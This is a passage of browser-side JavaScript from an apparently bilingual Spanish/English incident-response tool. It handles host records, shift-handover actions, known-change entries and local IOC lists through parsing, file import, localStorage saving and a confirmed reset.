    const r = opLib().parseFichas(FICHAS_TXT);
    FICHAS = r.fichas;
    $('fichasNote').textContent = L(`${fmtN(Object.keys(FICHAS).length)} equipo(s) con ficha.${r.errores.length ? ' Líneas sin equipo: ' + r.errores.join(', ') + '.' : ''}`, `${fmtN(Object.keys(FICHAS).length)} host(s) with a record.${r.errores.length ? ' Lines without a host: ' + r.errores.join(', ') + '.' : ''}`);
  });
  on('limpiarGlobales', () => {
    if (!confirm(L('Se borrarán los cambios conocidos, las fichas de equipo y las listas IOC de este navegador. Los casos no se tocan. ¿Continuar?', 'This deletes the known changes, host records and local IOC lists in this browser. Cases are not affected. Continue?'))) return;
    CAMBIOS = []; FICHAS = {}; FICHAS_TXT = ''; LISTAS = opLib().parseListasIOC(''); LISTAS_TXT = '';
    ['cambios', 'fichas', 'listasIOC'].forEach((k) => lsDel(k));
    if ($('fichasEq')) $('fichasEq').value = '';
    if ($('listasIOC')) $('listasIOC').value = '';
    if ($('fichasNote')) $('fichasNote').textContent = '';
    if ($('listasNote')) $('listasNote').textContent = '';
    renderCambios(); renderOperacion();
    toast(L('Ajustes globales borrados', 'Global settings deleted'), 'ok', 1800);
  });
  if ($('listasFile')) $('listasFile').onchange = () => {
    const f = $('listasFile').files && $('listasFile').files[0];
    if (!f) return;
    if (f.size > 5 * 1024 * 1024) { toast(L('El archivo supera 5 MB. Divídelo o pega solo los valores.', 'The file is over 5 MB. Split it or paste only the values.'), 'warn', 6000); return; }
    const rd = new FileReader();
    rd.onload = () => {
      const r = opLib().importarIOC(String(rd.result || ''));
      const actual = $('listasIOC').value.trim();
      $('listasIOC').value = (actual ? actual + '\n' : '') + r.texto;
      $('listasNote').textContent = L(`${fmtN(r.n)} valor(es) leídos de ${r.origen}. Revísalos y pulsa Guardar listas.`, `${fmtN(r.n)} value(s) read from ${r.origen}. Review them and press Save lists.`);
      $('listasFile').value = '';
    };
    rd.onerror = () => toast(L('No se pudo leer el archivo.', 'The file could not be read.'), 'err', 5000);
    rd.readAsText(f);
  };
  on('applyListas', () => {
    LISTAS_TXT = $('listasIOC').value;
    lsSet('listasIOC', LISTAS_TXT);
    LISTAS = opLib().parseListasIOC(LISTAS_TXT);
    $('listasNote').textContent = L(`${fmtN(LISTAS.total)} valor(es).${LISTAS.errores.length ? ' Líneas no reconocidas: ' + LISTAS.errores.join(', ') + '.' : ''}`, `${fmtN(LISTAS.total)} value(s).${LISTAS.errores.length ? ' Unrecognized lines: ' + LISTAS.errores.join(', ') + '.' : ''}`);
    renderOperacion();
  });
  document.addEventListener('click', (ev) => {
    const t = ev.target; if (!t || !t.closest) return;
    const add = t.closest('[data-rel-add]'); if (add) { registrarRelevo(add.dataset.relAdd); return; }
    const txt = t.closest('[data-rel-txt]'); if (txt) { descargarRelevo(txt.dataset.relTxt); return; }
    const op = t.closest('[data-rel-open]'); if (op) { openIncident(op.dataset.relOpen); return; }
    const del = t.closest('[data-cambio-del]');
    if (del) { CAMBIOS = CAMBIOS.filter((c) => c.id !== del.dataset.cambioDel); lsSet('cambios', CAMBIOS); renderCambios(); }
  });
  if ($('fichasEq')) $('fichasEq').value = FICHAS_TXT;
  if ($('listasIOC')) $('listasIOC').value = LISTAS_TXT;
  if ($('fichasNote')) $('fichasNote').textContent = L(`${fmtN(Object.keys(FICHAS).length)} equipo(s) con ficha.`, `${fmtN(Object.keys(FICHAS).length)} host(s) with a record.`);
  if ($('listasNote')) $('listasNote').textContent = LISTAS && LISTAS.total ? L(`${fmtN(LISTAS.total)} valor(es).`, `${fmtN(LISTAS.total)} value(s).`) : '';
  renderCambios();
  renderOperacion();
}
